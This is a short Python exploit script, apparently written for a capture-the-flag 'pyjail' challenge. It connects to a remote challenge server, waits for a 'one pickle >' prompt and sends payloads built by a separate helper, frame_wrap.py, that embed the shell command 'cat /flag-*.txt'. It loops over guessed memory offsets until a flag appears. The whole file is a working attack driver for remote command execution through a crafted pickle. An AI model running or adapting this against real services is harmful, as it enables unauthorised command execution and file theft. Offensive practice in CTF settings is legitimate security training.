#!/usr/bin/env python3
import socket, subprocess, sys, time

host, port = 'challs.pyjail.club', 28917
deltas = ['0x126dce0', '0x126ece0', '0x126fce0', '0x1270ce0']
cmd = 'cat /flag-*.txt /srv/flag-*.txt 2>/dev/null'
for attempt in range(3):
    for delta in deltas:
        payload = subprocess.check_output([sys.executable, 'frame_wrap.py', cmd, delta]) + b'\n'
        print(f'[*] attempt {attempt+1}, delta {delta}, {len(payload)//2} bytes', flush=True)
        try:
            with socket.create_connection((host, port), timeout=10) as s:
                s.settimeout(15)
                buf = b''
                while b'one pickle > ' not in buf:
                    chunk = s.recv(4096)
                    if not chunk: break
                    buf += chunk
                s.sendall(payload)
                while True:
                    try: chunk = s.recv(4096)
                    except socket.timeout: break
                    if not chunk: break
                    buf += chunk
            text = buf.decode(errors='replace')
            print(text, flush=True)
            if 'jail{' in text:
                raise SystemExit(0)
        except (OSError, TimeoutError) as e:
            print(f'[!] {e}', flush=True)
        time.sleep(.3)
raise SystemExit(1)
